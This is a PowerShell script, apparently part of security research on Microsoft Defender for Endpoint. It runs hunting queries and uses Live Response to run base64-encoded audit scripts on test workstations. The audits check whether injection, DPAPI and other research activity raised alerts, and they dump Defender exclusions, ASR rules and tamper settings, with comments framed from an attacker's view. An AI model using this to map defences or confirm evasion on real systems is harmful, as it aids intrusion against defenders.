Write-Output "`n=== S7: EXPANDED AH DETECTION AUDIT ==="

function Run-AHQuery($key, $query) {
    Write-Output "  $key..."
    try {
        $body = @{ Query = $query }
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" -Headers $headers -Method POST -Body ($body | ConvertTo-Json -Depth 5)
        $rows = @()
        foreach ($r in $resp.Results) {
            $props = $r | Get-Member -MemberType NoteProperty | Select-Object -ExpandProperty Name
            $vals = ($props | ForEach-Object { "$_=$($r.$_)" }) -join ' '
            $rows += $vals
        }
        $out = "Rows=$($resp.Results.Count)`n" + ($rows -join "`n")
        Log-Result $key "SUCCESS" $out
        return $resp.Results
    } catch {
        Log-Result $key "FAILED" $_.Exception.Message
        return @()
    }
}

# T1: Table inventory -- how many events per table in last 2h
Run-AHQuery "S7_T01_TABLE_COUNTS" "union DeviceProcessEvents, DeviceFileEvents, DeviceRegistryEvents, DeviceNetworkEvents, DeviceEvents, DeviceImageLoadEvents, DeviceLogonEvents | where Timestamp > ago(2h) | summarize n=count() by Type=iff(Source != '', Source, 'unknown') | order by n desc"

# T2: Process events -- ALL SenseIR children with full command lines
Run-AHQuery "S7_T02_PROC_DETAIL" "DeviceProcessEvents | where Timestamp > ago(2h) | where InitiatingProcessParentFileName =~ 'SenseIR.exe' or InitiatingProcessFileName =~ 'SenseIR.exe' | project Timestamp, DeviceName, FileName, ProcessCommandLine, InitiatingProcessFileName, ActionType | order by Timestamp desc | take 50"

# T3: Process events -- csc.exe (C# compilation from Add-Type)
Run-AHQuery "S7_T03_CSC_COMPILE" "DeviceProcessEvents | where Timestamp > ago(2h) | where FileName =~ 'csc.exe' | project Timestamp, DeviceName, ProcessCommandLine, InitiatingProcessFileName, InitiatingProcessParentFileName | order by Timestamp desc | take 20"

# T4: DeviceAlertEvents -- zero alert verification
Run-AHQuery "S7_T04_ALERTS" "DeviceAlertEvents | where Timestamp > ago(2h) | summarize n=count() by DeviceName, Title, Severity, Category | order by Timestamp desc"

# T5: DeviceEvents -- ALL action types with counts per machine
Run-AHQuery "S7_T05_EVENTS_ALL" "DeviceEvents | where Timestamp > ago(2h) | summarize n=count() by ActionType, DeviceName | order by n desc | take 50"

# T6: Injection/memory APIs -- OpenProcess, VirtualAlloc, WriteProcessMemory, CreateRemoteThread
Run-AHQuery "S7_T06_INJECTION_APIS" "DeviceEvents | where Timestamp > ago(2h) | where ActionType in ('CreateRemoteThreadApiCall','NtAllocateVirtualMemoryApiCall','NtProtectVirtualMemoryApiCall','WriteProcessMemoryApiCall','NtAllocateVirtualMemoryRemoteApiCall','ReadProcessMemoryApiCall','OpenProcessApiCall') | project Timestamp, DeviceName, ActionType, InitiatingProcessFileName, AdditionalFields | order by Timestamp desc | take 50"

# T7: AMSI/AV detection events
Run-AHQuery "S7_T07_AMSI_AV" "DeviceEvents | where Timestamp > ago(2h) | where ActionType in ('AntivirusDetection','AmsiDetection','AntivirusScanCompleted','AntivirusEmergencyUpdatesInstalled') | project Timestamp, DeviceName, ActionType, FileName, AdditionalFields | order by Timestamp desc | take 30"

# T8: DeviceFileEvents -- files created/modified by our activities
Run-AHQuery "S7_T08_FILE_EVENTS" "DeviceFileEvents | where Timestamp > ago(2h) | where InitiatingProcessParentFileName =~ 'SenseIR.exe' or InitiatingProcessFileName =~ 'powershell.exe' | summarize n=count() by ActionType, FileName, FolderPath, DeviceName | order by n desc | take 40"

# T9: DeviceRegistryEvents -- registry modifications
Run-AHQuery "S7_T09_REG_EVENTS" "DeviceRegistryEvents | where Timestamp > ago(2h) | where InitiatingProcessFileName in~ ('powershell.exe','SenseIR.exe') | project Timestamp, DeviceName, ActionType, RegistryKey, RegistryValueName, InitiatingProcessFileName | order by Timestamp desc | take 30"

# T10: DeviceNetworkEvents -- outbound connections from our processes
Run-AHQuery "S7_T10_NET_EVENTS" "DeviceNetworkEvents | where Timestamp > ago(2h) | where InitiatingProcessFileName in~ ('powershell.exe','cmd.exe') or InitiatingProcessParentFileName =~ 'SenseIR.exe' | project Timestamp, DeviceName, RemoteIP, RemotePort, RemoteUrl, ActionType, InitiatingProcessFileName | order by Timestamp desc | take 30"

# T11: DeviceImageLoadEvents -- DLLs loaded (especially dbghelp, amsi, ntdll)
Run-AHQuery "S7_T11_DLL_LOADS" "DeviceImageLoadEvents | where Timestamp > ago(2h) | where InitiatingProcessParentFileName =~ 'SenseIR.exe' | project Timestamp, DeviceName, FileName, FolderPath, InitiatingProcessFileName, SHA256 | order by Timestamp desc | take 40"

# T12: DeviceLogonEvents -- any logon events during our testing
Run-AHQuery "S7_T12_LOGON" "DeviceLogonEvents | where Timestamp > ago(2h) | project Timestamp, DeviceName, ActionType, AccountName, AccountDomain, LogonType, IsLocalAdmin | order by Timestamp desc | take 20"

# T13: DPAPI access telemetry
Run-AHQuery "S7_T13_DPAPI" "DeviceEvents | where Timestamp > ago(2h) | where ActionType == 'DpapiAccessed' | project Timestamp, DeviceName, InitiatingProcessFileName, AdditionalFields | order by Timestamp desc | take 20"

# T14: Named pipe events (can reveal our process communication)
Run-AHQuery "S7_T14_PIPES" "DeviceEvents | where Timestamp > ago(2h) | where ActionType == 'NamedPipeEvent' | project Timestamp, DeviceName, AdditionalFields, InitiatingProcessFileName | order by Timestamp desc | take 20"

# T15: ASR audit events (rules in audit mode)
Run-AHQuery "S7_T15_ASR" "DeviceEvents | where Timestamp > ago(2h) | where ActionType startswith 'Asr' or ActionType startswith 'ControlledFolder' or ActionType startswith 'ExploitGuard' | summarize n=count() by ActionType, DeviceName | order by n desc"

# T16: PowerShell command lines with hashes (what SenseIR actually launched)
Run-AHQuery "S7_T16_PS_CMDLINES" "DeviceProcessEvents | where Timestamp > ago(2h) | where FileName =~ 'powershell.exe' and InitiatingProcessFileName =~ 'SenseIR.exe' | project Timestamp, DeviceName, ProcessCommandLine, SHA256, MD5 | order by Timestamp desc | take 20"

# T17: Full technique breakdown -- summarize ALL security-relevant events per machine
Run-AHQuery "S7_T17_TECHNIQUE_MAP" "DeviceEvents | where Timestamp > ago(2h) | where ActionType in ('CreateRemoteThreadApiCall','NtAllocateVirtualMemoryApiCall','NtProtectVirtualMemoryApiCall','WriteProcessMemoryApiCall','ReadProcessMemoryApiCall','DpapiAccessed','AntivirusDetection','NamedPipeEvent','ProcessCreatedUsingWmiQuery','FirewallOutboundConnectionBlocked','ServiceInstalled') | summarize n=count() by ActionType, DeviceName | order by ActionType asc"

########################################################################
# S8: WINDOWS EVENT LOGS FROM INSIDE THE VM (ws4)
# Read actual defender/security/PS logs from the machine itself
########################################################################
Write-Output "`n=== S8: WINDOWS EVENT LOGS (FROM INSIDE) ==="

$eventLogCode = @'
Write-Output "=== EVENTLOG_DEEP ==="
$now = Get-Date
$oneHrAgo = $now.AddHours(-2)

# 1. Microsoft-Windows-Windows Defender/Operational -- last 50 events
Write-Output "`n--- DEFENDER_OPERATIONAL ---"
try {
    $defEvents = Get-WinEvent -LogName 'Microsoft-Windows-Windows Defender/Operational' -MaxEvents 50 -ErrorAction SilentlyContinue |
        Where-Object { $_.TimeCreated -ge $oneHrAgo }
    Write-Output "DefenderOp: $($defEvents.Count) events in last 2h"
    foreach ($e in $defEvents) {
        $msg = $e.Message -replace "`r`n"," " -replace "`n"," "
        if ($msg.Length -gt 200) { $msg = $msg.Substring(0,200) }
        Write-Output "  [$($e.TimeCreated.ToString('HH:mm:ss'))] ID=$($e.Id) Level=$($e.LevelDisplayName) $msg"
    }
} catch { Write-Output "DefenderOp: ERROR $_" }

# 2. Security log -- focus on logon (4624), privilege use (4672,4673), process creation (4688)
Write-Output "`n--- SECURITY_LOG ---"
try {
    $secEvents = Get-WinEvent -LogName 'Security' -MaxEvents 100 -ErrorAction SilentlyContinue |
        Where-Object { $_.TimeCreated -ge $oneHrAgo -and $_.Id -in @(4624,4625,4672,4673,4688,4689,4697,4698,4699,4702,4703,4719,4720,4732,4756,5140,5145) }
    Write-Output "Security: $($secEvents.Count) relevant events in last 2h"
    $secSummary = $secEvents | Group-Object Id | Sort-Object Count -Descending
    foreach ($g in $secSummary) {
        $label = switch ($g.Name) {
            '4624' { 'Logon' } '4625' { 'FailedLogon' } '4672' { 'SpecialPrivs' }
            '4673' { 'PrivUse' } '4688' { 'ProcessCreate' } '4689' { 'ProcessExit' }
            '4697' { 'ServiceInstall' } '4698' { 'TaskCreate' } '4699' { 'TaskDelete' }
            '4702' { 'TaskUpdate' } '4703' { 'TokenAdjust' } '4719' { 'AuditPolicyChange' }
            '4720' { 'UserCreate' } '4732' { 'GroupAdd' } '4756' { 'UniversalGroupAdd' }
            '5140' { 'ShareAccess' } '5145' { 'ShareDetail' }
            default { "ID$($g.Name)" }
        }
        Write-Output "  EventID=$($g.Name) ($label): $($g.Count) events"
    }
    # Show last 10 process creation events (4688) with command lines
    $procEvents = $secEvents | Where-Object { $_.Id -eq 4688 } | Select-Object -First 10
    foreach ($pe in $procEvents) {
        $xml = [xml]$pe.ToXml()
        $newProc = ($xml.Event.EventData.Data | Where-Object { $_.Name -eq 'NewProcessName' }).'#text'
        $cmdLine = ($xml.Event.EventData.Data | Where-Object { $_.Name -eq 'CommandLine' }).'#text'
        $parentProc = ($xml.Event.EventData.Data | Where-Object { $_.Name -eq 'ParentProcessName' }).'#text'
        if ($cmdLine -and $cmdLine.Length -gt 150) { $cmdLine = $cmdLine.Substring(0,150) }
        Write-Output "  4688 [$($pe.TimeCreated.ToString('HH:mm:ss'))] $newProc parent=$parentProc cmd=$cmdLine"
    }
} catch { Write-Output "Security: ERROR $_" }

# 3. PowerShell/Operational -- ScriptBlock logging + module logging
Write-Output "`n--- POWERSHELL_OPERATIONAL ---"
try {
    $psEvents = Get-WinEvent -LogName 'Microsoft-Windows-PowerShell/Operational' -MaxEvents 50 -ErrorAction SilentlyContinue |
        Where-Object { $_.TimeCreated -ge $oneHrAgo }
    Write-Output "PSOperational: $($psEvents.Count) events in last 2h"
    $psSummary = $psEvents | Group-Object Id | Sort-Object Count -Descending
    foreach ($g in $psSummary) {
        $label = switch ($g.Name) {
            '4103' { 'ModuleLog' } '4104' { 'ScriptBlock' } '4105' { 'CmdStart' }
            '4106' { 'CmdStop' } '40961' { 'PSEngineStart' } '40962' { 'PSEngineStop' }
            '53504' { 'PSReadyForInput' }
            default { "ID$($g.Name)" }
        }
        Write-Output "  EventID=$($g.Name) ($label): $($g.Count) events"
    }
    # Show last 5 ScriptBlock events (4104) -- what code was logged
    $sbEvents = $psEvents | Where-Object { $_.Id -eq 4104 } | Select-Object -First 5
    foreach ($sb in $sbEvents) {
        $scriptText = $sb.Properties[2].Value
        if ($scriptText -and $scriptText.Length -gt 200) { $scriptText = $scriptText.Substring(0,200) }
        Write-Output "  4104 [$($sb.TimeCreated.ToString('HH:mm:ss'))] path=$($sb.Properties[4].Value) text=$scriptText"
    }
} catch { Write-Output "PSOperational: ERROR $_" }

# 4. Windows PowerShell (classic) log
Write-Output "`n--- WINDOWS_POWERSHELL ---"
try {
    $classicPS = Get-WinEvent -LogName 'Windows PowerShell' -MaxEvents 30 -ErrorAction SilentlyContinue |
        Where-Object { $_.TimeCreated -ge $oneHrAgo }
    Write-Output "ClassicPS: $($classicPS.Count) events in last 2h"
    $cpsSummary = $classicPS | Group-Object Id | Sort-Object Count -Descending
    foreach ($g in $cpsSummary) {
        Write-Output "  EventID=$($g.Name): $($g.Count) events"
    }
} catch { Write-Output "ClassicPS: ERROR $_" }

# 5. SENSE/ATP log
Write-Output "`n--- SENSE_LOG ---"
try {
    $senseEvents = Get-WinEvent -LogName 'Microsoft-Windows-SENSE/Operational' -MaxEvents 30 -ErrorAction SilentlyContinue |
        Where-Object { $_.TimeCreated -ge $oneHrAgo }
    Write-Output "SENSE: $($senseEvents.Count) events in last 2h"
    foreach ($e in ($senseEvents | Select-Object -First 15)) {
        $msg = $e.Message -replace "`r`n"," " -replace "`n"," "
        if ($msg.Length -gt 200) { $msg = $msg.Substring(0,200) }
        Write-Output "  [$($e.TimeCreated.ToString('HH:mm:ss'))] ID=$($e.Id) $msg"
    }
} catch { Write-Output "SENSE: ERROR $_" }

# 6. Sysmon (if installed)
Write-Output "`n--- SYSMON ---"
try {
    $sysmonEvents = Get-WinEvent -LogName 'Microsoft-Windows-Sysmon/Operational' -MaxEvents 30 -ErrorAction SilentlyContinue |
        Where-Object { $_.TimeCreated -ge $oneHrAgo }
    Write-Output "Sysmon: $($sysmonEvents.Count) events in last 2h"
    $sysSummary = $sysmonEvents | Group-Object Id | Sort-Object Count -Descending
    foreach ($g in $sysSummary) {
        $label = switch ($g.Name) {
            '1' { 'ProcessCreate' } '3' { 'NetworkConnect' } '5' { 'ProcessTerminate' }
            '7' { 'ImageLoad' } '8' { 'CreateRemoteThread' } '10' { 'ProcessAccess' }
            '11' { 'FileCreate' } '12' { 'RegObject' } '13' { 'RegValue' }
            '15' { 'FileCreateStreamHash' } '17' { 'PipeCreated' } '18' { 'PipeConnected' }
            '22' { 'DNSQuery' } '23' { 'FileDelete' } '25' { 'ProcessTampering' }
            '26' { 'FileDeleteDetected' }
            default { "ID$($g.Name)" }
        }
        Write-Output "  EventID=$($g.Name) ($label): $($g.Count) events"
    }
} catch { Write-Output "Sysmon: NOT_INSTALLED or ERROR $_" }

# 7. All available log names matching security/defender/sense/atp
Write-Output "`n--- ALL_SECURITY_LOGS ---"
try {
    $allLogs = Get-WinEvent -ListLog * -ErrorAction SilentlyContinue |
        Where-Object { $_.LogName -match 'Defender|Sense|ATP|Security|Sysmon|AMSI|PowerShell|Audit' -and $_.RecordCount -gt 0 }
    foreach ($log in $allLogs) {
        Write-Output "  $($log.LogName) records=$($log.RecordCount) maxSize=$([math]::Round($log.MaximumSizeInBytes/1MB,1))MB"
    }
} catch { Write-Output "LogEnum: ERROR $_" }

Write-Output "=== EVENTLOG_DONE ==="
'@

$eventLogB64 = Encode-B64 $eventLogCode
Write-Output "S8_T1: Event log deep dive on ws4..."
$r = Execute-LR $ws4 'st3_b64exec.ps1' $eventLogB64 'iter5_eventlogs'
if ($r.Error) { Log-Result "S8_T1_EVENTLOGS" "FAILED" $r.Error }
else { Log-Result "S8_T1_EVENTLOGS" "SUCCESS" $r.Output }
Start-Sleep -Seconds 8

########################################################################
# S9: DEFENDER INTERNAL STATE DUMP (ws4)
# What does Defender itself think? Config, exclusions, threats, scans
########################################################################
Write-Output "`n=== S9: DEFENDER STATE ==="

$defenderStateCode = @'
Write-Output "=== DEFENDER_STATE ==="

# 1. Full MpPreference dump
Write-Output "`n--- MP_PREFERENCE ---"
try {
    $mp = Get-MpPreference
    $importantProps = @(
        'RealTimeProtectionEnabled','DisableBehaviorMonitoring','DisableIOAVProtection',
        'DisableRealtimeMonitoring','DisableScriptScanning','DisableRemovableDriveScanning',
        'MAPSReporting','SubmitSamplesConsent','PUAProtection',
        'CloudBlockLevel','CloudExtendedTimeout',
        'EnableNetworkProtection','EnableControlledFolderAccess',
        'ForceUseProxyOnly','DisableAutoExclusions',
        'DisableBlockAtFirstSeen','DisableEmailScanning',
        'SignatureScheduleDay','SignatureUpdateInterval',
        'AttackSurfaceReductionOnlyExclusions',
        'ControlledFolderAccessAllowedApplications',
        'ControlledFolderAccessProtectedFolders'
    )
    foreach ($prop in $importantProps) {
        $val = $mp.$prop
        if ($null -ne $val) {
            if ($val -is [array]) { $val = $val -join ',' }
            Write-Output "  $prop=$val"
        }
    }
    # Exclusions -- CRITICAL for attackers
    Write-Output "`n  EXCLUSIONS:"
    Write-Output "    PathExclusions=$($mp.ExclusionPath -join ',')"
    Write-Output "    ExtExclusions=$($mp.ExclusionExtension -join ',')"
    Write-Output "    ProcessExclusions=$($mp.ExclusionProcess -join ',')"
    Write-Output "    IPExclusions=$($mp.ExclusionIpAddress -join ',')"
} catch { Write-Output "  MpPreference: ERROR $_" }

# 2. MpComputerStatus -- current state
Write-Output "`n--- MP_STATUS ---"
try {
    $ms = Get-MpComputerStatus
    $statusProps = @(
        'AMRunningMode','AMServiceEnabled','AMServiceVersion',
        'AntispywareEnabled','AntispywareSignatureAge','AntispywareSignatureLastUpdated','AntispywareSignatureVersion',
        'AntivirusEnabled','AntivirusSignatureAge','AntivirusSignatureLastUpdated','AntivirusSignatureVersion',
        'BehaviorMonitorEnabled','IoavProtectionEnabled','IsTamperProtected',
        'NISEnabled','NISSignatureAge','NISSignatureVersion',
        'OnAccessProtectionEnabled','RealTimeProtectionEnabled','RealTimeScanDirection',
        'QuickScanAge','FullScanAge','QuickScanEndTime','FullScanEndTime',
        'DeviceControlDefaultEnforcement','DeviceControlPoliciesLastUpdated'
    )
    foreach ($prop in $statusProps) {
        $val = $ms.$prop
        if ($null -ne $val) { Write-Output "  $prop=$val" }
    }
} catch { Write-Output "  MpStatus: ERROR $_" }

# 3. Threat detection history
Write-Output "`n--- THREAT_HISTORY ---"
try {
    $threats = Get-MpThreatDetection | Select-Object -First 20
    Write-Output "  ThreatDetections: $(@($threats).Count)"
    foreach ($t in $threats) {
        Write-Output "  ThreatID=$($t.ThreatID) Status=$($t.ThreatStatusID) Process=$($t.ProcessName) time=$($t.InitialDetectionTime) action=$($t.CleaningActionID)"
    }
} catch { Write-Output "  ThreatDetection: ERROR $_" }

# 4. ASR Rules with names
Write-Output "`n--- ASR_RULES ---"
try {
    $asrIds = $mp.AttackSurfaceReductionRules_Ids
    $asrActions = $mp.AttackSurfaceReductionRules_Actions
    $asrNames = @{
        '56a863a9-875e-4185-98a7-b882c64b5ce5'='BlockAbuseExploitedVulnerableSigned'
        '7674ba52-37eb-4a4f-a9a1-f0f9a1619a2c'='BlockAdobeReaderChildProcess'
        'd4f940ab-401b-4efc-aadc-ad5f3c50688a'='BlockOfficeChildProcess'
        '3b576869-a4ec-4529-8536-b80a7769e899'='BlockOfficeExecutableContent'
        '75668c1f-73b5-4cf0-bb93-3ecf5cb7cc84'='BlockOfficeInjection'
        'd3e037e1-3eb8-44c8-a917-57927947596d'='BlockOfficeWin32ApiCalls'
        '5beb7efe-fd9a-4556-801d-275e5ffc04cc'='BlockExecutionObfuscatedScripts'
        'be9ba2d9-53ea-4cdc-84e5-9b1eeee46550'='BlockExecutableFromEmail'
        '92e97fa1-2edf-4476-bdd6-9dd0b4dddc7b'='BlockWin32ApiFromOfficeMacro'
        'b2b3f03d-6a65-4f7b-a9c7-1c7ef74a9ba4'='BlockUntrustedUnsignedProcessUSB'
        'c1db55ab-c21a-4637-bb3f-a12568109d35'='BlockFileBackedByRansomware'
        'd1e49aac-8f56-4280-b9ba-993a6d77406c'='BlockPSExecWMICommands'
        'e6db77e5-3df2-4cf1-b95a-636979351e5b'='BlockPersistenceWmiEventSub'
        '01443614-cd74-433a-b99e-2ecdc07bfc25'='BlockWScriptJScript'
        '26190899-1602-49e8-8b27-eb1d0a1ce869'='BlockOfficeComChildProcess'
        '9e6c4e1f-7d60-472f-ba1a-a39ef669e4b2'='BlockCredentialStealFromLsass'
    }
    if ($asrIds) {
        for ($i = 0; $i -lt $asrIds.Count; $i++) {
            $id = $asrIds[$i]
            $action = if ($asrActions -and $i -lt $asrActions.Count) { $asrActions[$i] } else { '?' }
            $name = if ($asrNames.ContainsKey($id.ToLower())) { $asrNames[$id.ToLower()] } else { 'Unknown' }
            $actionLabel = switch ($action) { 0 { 'Disabled' } 1 { 'Block' } 2 { 'Audit' } 6 { 'Warn' } default { "Mode$action" } }
            Write-Output "  $name ($id): $actionLabel"
        }
    }
} catch { Write-Output "  ASR: ERROR $_" }

# 5. Tamper Protection status
Write-Output "`n--- TAMPER_PROTECTION ---"
try {
    $tp = Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows Defender\Features' -EA SilentlyContinue
    if ($tp) {
        Write-Output "  TamperProtection=$($tp.TamperProtection)"
        Write-Output "  TamperProtectionSource=$($tp.TamperProtectionSource)"
    }
    $cloud = Get-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\Spynet' -EA SilentlyContinue
    if ($cloud) {
        Write-Output "  SpynetReporting=$($cloud.SpynetReporting)"
        Write-Output "  SubmitSamplesConsent=$($cloud.SubmitSamplesConsent)"
    }
} catch { Write-Output "  TamperProtection: ERROR $_" }

Write-Output "=== DEFENDER_STATE_DONE ==="
'@

$defenderStateB64 = Encode-B64 $defenderStateCode
Write-Output "S9_T1: Defender state dump on ws4..."
$r = Execute-LR $ws4 'st3_b64exec.ps1' $defenderStateB64 'iter5_defender_state'
if ($r.Error) { Log-Result "S9_T1_DEFENDER" "FAILED" $r.Error }
else { Log-Result "S9_T1_DEFENDER" "SUCCESS" $r.Output }
Start-Sleep -Seconds 8

########################################################################
# S10: CROSS-MACHINE EVENT LOG COMPARISON (ws2 Win10)
# Same event log queries on Win10 -- compare detection differences
########################################################################
Write-Output "`n=== S10: WS2 EVENT LOG COMPARISON ==="

$ws2EventCode = @'
Write-Output "=== WS2_EVENTLOG ==="
$now = Get-Date
$twoHrAgo = $now.AddHours(-2)

# Defender Operational
$defEv = @(Get-WinEvent -LogName 'Microsoft-Windows-Windows Defender/Operational' -MaxEvents 50 -EA SilentlyContinue | Where-Object { $_.TimeCreated -ge $twoHrAgo })
Write-Output "DEF_OP: $($defEv.Count) events"
foreach ($e in ($defEv | Select-Object -First 10)) {
    $msg = $e.Message -replace "`r`n"," " -replace "`n"," "
    if ($msg.Length -gt 150) { $msg = $msg.Substring(0,150) }
    Write-Output "  [$($e.TimeCreated.ToString('HH:mm:ss'))] ID=$($e.Id) $msg"
}

# Security - process creation events
$secEv = @(Get-WinEvent -LogName 'Security' -MaxEvents 100 -EA SilentlyContinue | Where-Object { $_.TimeCreated -ge $twoHrAgo -and $_.Id -in @(4624,4672,4688,4697,4698) })
Write-Output "SEC: $($secEv.Count) relevant events"
$secSum = $secEv | Group-Object Id | Sort-Object Count -Desc
foreach ($g in $secSum) { Write-Output "  ID=$($g.Name) n=$($g.Count)" }

# PowerShell Operational
$psEv = @(Get-WinEvent -LogName 'Microsoft-Windows-PowerShell/Operational' -MaxEvents 50 -EA SilentlyContinue | Where-Object { $_.TimeCreated -ge $twoHrAgo })
Write-Output "PS_OP: $($psEv.Count) events"
$psSum = $psEv | Group-Object Id | Sort-Object Count -Desc
foreach ($g in $psSum) { Write-Output "  ID=$($g.Name) n=$($g.Count)" }

# SENSE log
$senseEv = @(Get-WinEvent -LogName 'Microsoft-Windows-SENSE/Operational' -MaxEvents 20 -EA SilentlyContinue | Where-Object { $_.TimeCreated -ge $twoHrAgo })
Write-Output "SENSE: $($senseEv.Count) events"
foreach ($e in ($senseEv | Select-Object -First 5)) {
    $msg = $e.Message -replace "`r`n"," " -replace "`n"," "
    if ($msg.Length -gt 150) { $msg = $msg.Substring(0,150) }
    Write-Output "  [$($e.TimeCreated.ToString('HH:mm:ss'))] ID=$($e.Id) $msg"
}

# Defender status
try {
    $mp = Get-MpPreference
    $ms = Get-MpComputerStatus
    Write-Output "DEF_CONFIG: RT=$($ms.RealTimeProtectionEnabled) BM=$($ms.BehaviorMonitorEnabled) Tamper=$($ms.IsTamperProtected) AMMode=$($ms.AMRunningMode)"
    Write-Output "DEF_SIGS: AV=$($ms.AntivirusSignatureVersion) age=$($ms.AntivirusSignatureAge)d"
    Write-Output "DEF_EXCL: paths=$($mp.ExclusionPath -join ',') exts=$($mp.ExclusionExtension -join ',')"
} catch { Write-Output "DEF_CONFIG: ERROR $_" }

# All security-relevant logs
$allLogs = Get-WinEvent -ListLog * -EA SilentlyContinue | Where-Object { $_.LogName -match 'Defender|Sense|Security|PowerShell|Sysmon' -and $_.RecordCount -gt 0 }
Write-Output "LOG_LIST:"
foreach ($log in $allLogs) { Write-Output "  $($log.LogName) records=$($log.RecordCount)" }

Write-Output "=== WS2_DONE ==="
'@

$ws2EventB64 = Encode-B64 $ws2EventCode
Write-Output "S10_T1: Event logs on ws2 (Win10)..."
$r = Execute-LR $ws2 'st3_b64exec.ps1' $ws2EventB64 'iter5_ws2_events'
if ($r.Error) { Log-Result "S10_T1_WS2_EVENTS" "FAILED" $r.Error }
else { Log-Result "S10_T1_WS2_EVENTS" "SUCCESS" $r.Output }
Start-Sleep -Seconds 8

########################################################################
# S11: ADVANCED HUNTING -- HISTORICAL COMPARISON (2h vs 24h)
# Compare event counts: are our iter10 activities visible in historical data?
########################################################################
Write-Output "`n=== S11: AH HISTORICAL COMPARISON ==="

# T1: 2h vs 24h event counts per table per machine
Run-AHQuery "S11_T1_2H_COUNTS" "union DeviceProcessEvents, DeviceFileEvents, DeviceRegistryEvents, DeviceNetworkEvents, DeviceEvents, DeviceImageLoadEvents, DeviceLogonEvents | where Timestamp > ago(2h) | summarize n=count() by bin(Timestamp, 30m), Type=iff(Source != '', Source, 'unknown') | order by Timestamp desc"

# T2: Security technique events across ALL time (how noisy are we historically?)
Run-AHQuery "S11_T2_TECHNIQUE_24H" "DeviceEvents | where Timestamp > ago(24h) | where ActionType in ('CreateRemoteThreadApiCall','NtAllocateVirtualMemoryApiCall','NtProtectVirtualMemoryApiCall','WriteProcessMemoryApiCall','ReadProcessMemoryApiCall','DpapiAccessed','AntivirusDetection','ProcessCreatedUsingWmiQuery') | summarize n=count() by ActionType, bin(Timestamp, 1h) | order by Timestamp desc | take 50"

# T3: Our process spawns over last 24h (each LR session = new powershell.exe)
Run-AHQuery "S11_T3_SESSIONS_24H" "DeviceProcessEvents | where Timestamp > ago(24h) | where FileName =~ 'powershell.exe' and InitiatingProcessFileName =~ 'SenseIR.exe' | summarize Sessions=count() by DeviceName, bin(Timestamp, 1h) | order by Timestamp desc | take 30"

# T4: DeviceAlertEvents last 24h (any alerts at all from our ENTIRE research?)
Run-AHQuery "S11_T4_ALERTS_24H" "DeviceAlertEvents | where Timestamp > ago(24h) | project Timestamp, DeviceName, Title, Severity, Category | order by Timestamp desc | take 20"

########################################################################
# SAVE RESULTS
########################################################################
Write-Output "`n=== SAVING RESULTS ==="
$results | ConvertTo-Json -Depth 5 | Set-Content $resultFile -Encoding UTF8
Write-Output "Saved: $resultFile ($($results.Keys.Count) results)"

# Summary
Write-Output ""
Write-Output "========================================="
Write-Output "ITER5 COMPLETE -- EXPANDED WITH DEFENDER VIEW"
$passed = @($results.Values | Where-Object { $_.Status -match 'SUCCESS|ZERO_ALERTS' }).Count
$failed = @($results.Values | Where-Object { $_.Status -match 'FAIL' }).Count
$other = $results.Keys.Count - $passed - $failed
Write-Output "PASSED=$passed FAILED=$failed OTHER=$other TOTAL=$($results.Keys.Count)"
foreach ($k in ($results.Keys | Sort-Object)) {
    $v = $results[$k]
    $outPrev = if ($v.Output -and $v.Output.Length -gt 100) { $v.Output.Substring(0,100) + "..." } else { $v.Output }
    Write-Output "  $k = $($v.Status): $outPrev"
}
Write-Output "========================================="
